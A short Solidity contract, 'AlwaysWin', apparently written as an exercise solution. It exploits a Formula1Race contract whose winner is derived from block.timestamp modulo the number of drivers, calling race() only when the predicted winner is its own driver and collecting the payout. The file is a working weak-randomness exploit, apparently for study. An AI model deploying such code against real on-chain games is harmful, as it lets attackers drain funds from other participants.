// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.27;

import '../Formula1Driver.sol';
import '../Formula1Race.sol';

// Uncomment this line to use console.log
// import "hardhat/console.sol";

contract AlwaysWin {
    address public immutable f1Race;
    address public immutable f1Driver;
    uint256 public immutable myDriverId;

    constructor(address _f1Race, uint256 _myDriverId) {
        f1Race = _f1Race;
        f1Driver = Formula1Race(payable(f1Race)).f1Driver();
        myDriverId = _myDriverId;
    }

    function tryWin() external {
        uint256 numberOfDrivers = Formula1Driver(f1Driver).totalSupply();
        uint256 winnerDriverId = block.timestamp % numberOfDrivers;
        if (winnerDriverId == myDriverId) Formula1Race(payable(f1Race)).race();
    }

    receive() external payable {}
}
